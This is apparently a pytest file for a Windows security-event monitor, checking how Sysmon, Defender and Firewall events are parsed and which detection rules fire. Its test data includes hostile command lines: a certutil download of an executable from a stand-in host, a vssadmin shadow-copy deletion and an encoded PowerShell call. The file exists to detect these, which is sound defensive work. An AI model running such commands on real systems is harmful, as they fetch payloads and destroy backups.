"""Sysmon, Windows Defender and Windows Firewall events: how they are read and what the rules make of them."""
from datetime import datetime, timedelta

import pytest

from app.database.repositories import EventRepository
from app.detection.windows_rules import DefenderDetection, FirewallChanged, SecurityToolDisabled, SuspiciousProcess
from app.domain import EventType, Severity
from app.processors.normalizer import normalize
from app.processors.parser import parse_windows_record
from app.system.windows_eventlog import CHANNELS, WindowsEventLogCollector, build_query
from tests.eventlog_samples import event_xml, wrap

SYSMON = "Microsoft-Windows-Sysmon/Operational"
DEFENDER = "Microsoft-Windows-Windows Defender/Operational"
FIREWALL = "Microsoft-Windows-Windows Firewall With Advanced Security/Firewall"
T0 = "2026-11-23T10:00:00"


def record(channel, event_id, **data):
    return {"EventID": str(event_id), "Channel": channel, "Computer": "WS1", "TimeCreated": T0 + ".000Z", **data}


# ---- reading -------------------------------------------------------------------------------------------------------
def test_sysmon_process_creation_keeps_the_command_line():
    parsed = parse_windows_record(record(SYSMON, 1, Image=r"C:\Windows\System32\certutil.exe",
                                         CommandLine="certutil -urlcache -f http://x/a.exe a.exe", User=r"WS1\bob"))
    event = normalize(parsed, "windows")
    assert event.event_type is EventType.process_created and event.username == "bob" and event.service == "certutil.exe"
    assert event.metadata["command"] == "certutil -urlcache -f http://x/a.exe a.exe"
    assert "certutil.exe" in event.message


def test_sysmon_dns_lookups_are_events_without_a_user():
    event = normalize(parse_windows_record(record(SYSMON, 22, QueryName="evil.example.com", Image="x.exe")), "windows")
    assert event.event_type is EventType.dns_query and event.metadata["query"] == "evil.example.com" and event.username is None
    assert event.message == "DNS lookup: evil.example.com"


def test_defender_detections_carry_the_threat_and_its_severity():
    event = normalize(parse_windows_record(record(DEFENDER, 1116, **{
        "Threat Name": "Trojan:Win32/Test", "Path": r"file:_C:\a.exe", "Severity Name": "Severe",
        "Detection User": r"WS1\bob"})), "windows")
    assert event.event_type is EventType.defender_detection and event.severity is Severity.critical
    assert event.service == "Trojan:Win32/Test" and event.username == "bob"
    assert event.message == r"Windows Defender detected Trojan:Win32/Test in file:_C:\a.exe"


@pytest.mark.parametrize("eid", [5001, 5010, 5012])
def test_defender_protection_being_turned_off(eid):
    event = normalize(parse_windows_record(record(DEFENDER, eid)), "windows")
    assert event.event_type is EventType.security_tool_disabled and event.severity is Severity.high


def test_firewall_changes_name_the_rule_and_hide_a_bare_sid():
    event = normalize(parse_windows_record(record(FIREWALL, 2004, RuleName="Allow 4444", ModifyingUser="S-1-5-18")), "windows")
    assert event.event_type is EventType.firewall_change and event.service == "Allow 4444" and event.username is None
    named = normalize(parse_windows_record(record(FIREWALL, 2006, RuleName="x", ModifyingUser="bob")), "windows")
    assert named.username == "bob" and named.message == "Windows Firewall rule deleted: x"


def test_the_same_event_id_elsewhere_is_not_mistaken_for_one_of_these():
    for channel in ("Application", "Microsoft-Windows-Kernel-General", "System"):
        assert parse_windows_record(record(channel, 1))["event_hint"] == "generic"
        assert parse_windows_record(record(channel, 1116))["event_hint"] == "generic"
        assert parse_windows_record(record(channel, 2004))["event_hint"] == "generic"


# ---- the collectors ------------------------------------------------------------------------------------------------
def test_the_new_channels_ask_only_for_their_listed_events():
    assert CHANNELS["Sysmon"].channel == SYSMON and CHANNELS["Sysmon"].event_ids == (1, 22)
    query = build_query(CHANNELS["Defender"], after_id=500)
    assert "EventID=1116" in query and "EventID=5001" in query and "EventRecordID>500" in query
    assert "EventID=2004" in build_query(CHANNELS["Firewall"], None)


def test_a_missing_sysmon_log_is_reported_as_unavailable():
    collector = WindowsEventLogCollector("Sysmon", runner=lambda args: (15007, ""))
    assert collector.id == "windows-sysmon" and collector.access() == "unavailable"


def test_the_collector_list_on_windows_has_the_new_sources(monkeypatch):
    from app.system import registry
    monkeypatch.setattr(registry.sys, "platform", "win32")
    ids = [c.id for c in registry.build_collectors()]
    assert {"windows-sysmon", "windows-defender", "windows-firewall"} <= set(ids)


# ---- the rules -----------------------------------------------------------------------------------------------------
def stored(session, *events):
    return EventRepository(session).add_many(list(events))


def event(parsed_record):
    return normalize(parse_windows_record(parsed_record), "windows")


def test_a_defender_detection_raises_one_alert_per_computer_and_threat(session):
    mk = lambda i, threat, sev="Severe": event(record(DEFENDER, 1116, **{  # noqa: E731
        "Threat Name": threat, "Severity Name": sev, "Path": f"C:\\f{i}.exe", "Detection User": "bob"}))
    new = stored(session, mk(1, "Trojan:A"), mk(2, "Trojan:A"), mk(3, "Trojan:B", "Low"))
    ds = DefenderDetection().evaluate(new, EventRepository(session))
    assert sorted((d.key, d.severity.value, d.occurrences) for d in ds) == [
        ("HZ-024|WS1|Trojan:A", "critical", 2), ("HZ-024|WS1|Trojan:B", "high", 1)]
    assert "Trojan:A on WS1" in next(d for d in ds if d.occurrences == 2).description


def test_defender_being_turned_off_is_one_alert_per_computer(session):
    new = stored(session, event(record(DEFENDER, 5001)), event(record(DEFENDER, 5001, TimeCreated="x")) if False else
                 event({**record(DEFENDER, 5001), "TimeCreated": "2026-11-23T10:05:00.000Z"}))
    ds = SecurityToolDisabled().evaluate(new, EventRepository(session))
    assert len(ds) == 1 and ds[0].occurrences == 2 and "real-time protection" in ds[0].description


def test_a_firewall_change_alerts_unless_the_rule_is_ignored(session):
    new = stored(session, event(record(FIREWALL, 2004, RuleName="Allow 4444", ModifyingUser="bob")),
                 event({**record(FIREWALL, 2004, RuleName="Teams", ModifyingUser="bob"), "TimeCreated": "2026-11-23T10:01:00.000Z"}))
    assert {d.key for d in FirewallChanged().evaluate(new, EventRepository(session))} == {
        "HZ-026|WS1|Allow 4444", "HZ-026|WS1|Teams"}
    ds = FirewallChanged(params={"ignore": ["teams"]}).evaluate(new, EventRepository(session))
    assert [d.key for d in ds] == ["HZ-026|WS1|Allow 4444"] and ds[0].username == "bob"


@pytest.mark.parametrize("command,flagged", [
    ("certutil -urlcache -f http://x/a.exe a.exe", True), ("vssadmin delete shadows /all /quiet", True),
    ("powershell -EncodedCommand SQBFAFgA", True), ("notepad.exe C:\\notes.txt", False), ("chrome.exe --new-window", False)])
def test_suspicious_command_lines(session, command, flagged):
    new = stored(session, event(record(SYSMON, 1, Image="C:\\x.exe", CommandLine=command, User="WS1\\bob")))
    ds = SuspiciousProcess().evaluate(new, EventRepository(session))
    assert bool(ds) is flagged
    if flagged:
        assert ds[0].rule_id == "HZ-027" and ds[0].username == "bob" and command[:20] in ds[0].description


def test_other_process_events_are_left_alone(session):
    new = stored(session, event(record("Security", 4624, TargetUserName="bob", LogonType="2")))
    assert SuspiciousProcess().evaluate(new, EventRepository(session)) == []


# ---- importing a file with these events ----------------------------------------------------------------------------
def test_an_exported_file_with_these_events_is_imported_and_alerts(session):
    from app.services.ingestion import import_logs
    xml = wrap(
        event_xml(SYSMON, 1, 1, T0, {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -f http://x/a.exe a.exe",
                                      "User": "WS-DEMO\\bob"}),
        event_xml(DEFENDER, 1116, 2, T0, {"Threat Name": "Trojan:Win32/Test", "Severity Name": "High", "Path": "C:\\a.exe"}),
        event_xml(DEFENDER, 5001, 3, T0, {}),
        event_xml(FIREWALL, 2004, 4, T0, {"RuleName": "Allow 4444"}),
        event_xml(SYSMON, 22, 5, T0, {"QueryName": "evil.example.com"}))
    result = import_logs(session, "windows", "export.xml", xml.encode())
    assert result["imported"] == 5
    from app.database.models import AlertRow
    rules = {a.rule_id for a in session.query(AlertRow).all()}
    assert {"HZ-024", "HZ-025", "HZ-026", "HZ-027"} <= rules
